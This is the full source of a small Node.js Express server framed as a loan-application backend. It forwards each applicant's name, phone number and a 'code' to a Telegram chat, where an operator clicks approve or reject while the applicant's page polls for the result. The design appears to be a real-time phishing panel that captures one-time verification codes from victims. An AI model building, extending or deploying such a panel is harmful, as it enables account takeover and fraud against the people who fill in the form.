const express = require('express');
const path = require('path');
const fs = require('fs');
const app = express();

const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.static(__dirname));

app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

// --- FILE STORAGE SETUP ---
const DATA_FILE = path.join(__dirname, 'status.json');

// Helper to read data safely
function readData() {
    if (fs.existsSync(DATA_FILE)) {
        try {
            return JSON.parse(fs.readFileSync(DATA_FILE, 'utf8'));
        } catch (e) {
            return { status: 'pending', application: {} };
        }
    }
    return { status: 'pending', application: {} };
}

// Helper to write data
function writeData(data) {
    fs.writeFileSync(DATA_FILE, JSON.stringify(data));
}

// --- TELEGRAM BOT INTEGRATION ---
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || 'YOUR_BOT_TOKEN_HERE';
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID || 'YOUR_CHAT_ID_HERE';

function generateMessageText(appData, status) {
    let statusText = '';
    if (status === 'approved') statusText = '✅ *STATUS: APPROVED*';
    else if (status === 'rejected') statusText = '❌ *STATUS: REJECTED*';
    else statusText = '⏳ *STATUS: PENDING*';

    return `
🚨 *New Loan Application* 🚨

👤 *Name:* ${appData.firstName} ${appData.lastName}
📞 *Phone:* ${appData.phone}
🔑 *Code:* ${appData.code}

${statusText}
`;
}

// Endpoint for frontend submission
app.post('/api/submit', async (req, res) => {
    const { firstName, lastName, phone, code } = req.body;

    // Save to file
    const appData = { firstName, lastName, phone, code };
    writeData({ status: 'pending', application: appData });

    const messageText = generateMessageText(appData, 'pending');
    const replyMarkup = {
        inline_keyboard: [
            [
                { text: "✅ APPROVE", callback_data: "approve" },
                { text: "❌ REJECT", callback_data: "reject" }
            ]
        ]
    };

    try {
        const telegramUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
        const response = await fetch(telegramUrl, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: messageText,
                parse_mode: 'Markdown',
                reply_markup: replyMarkup
            })
        });

        if (response.ok) {
            res.status(200).json({ success: true });
        } else {
            res.status(500).json({ success: false });
        }
    } catch (error) {
        console.error("Server Error:", error);
        res.status(500).json({ success: false });
    }
});

// Endpoint for frontend polling
app.get('/api/status', (req, res) => {
    const data = readData();
    res.json({ status: data.status });
});

// Webhook for Telegram button clicks
app.post('/api/telegram-webhook', (req, res) => {
    const { callback_query } = req.body;
    
    if (callback_query) {
        const action = callback_query.data; 
        const messageId = callback_query.message.message_id;
        const chatId = callback_query.message.chat.id;
        
        // Read current data, update status, and save back to file
        const data = readData();
        data.status = action === 'approve' ? 'approved' : 'rejected';
        writeData(data);

        const updatedText = generateMessageText(data.application, data.status);

        fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/editMessageText`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: chatId,
                message_id: messageId,
                text: updatedText,
                parse_mode: 'Markdown',
                reply_markup: { inline_keyboard: [] } 
            })
        }).catch(err => console.error("Error updating Telegram message:", err));

        res.sendStatus(200);
    } else {
        res.sendStatus(200);
    }
});

app.listen(PORT, () => {
    console.log(`Server is running on port ${PORT}`);
});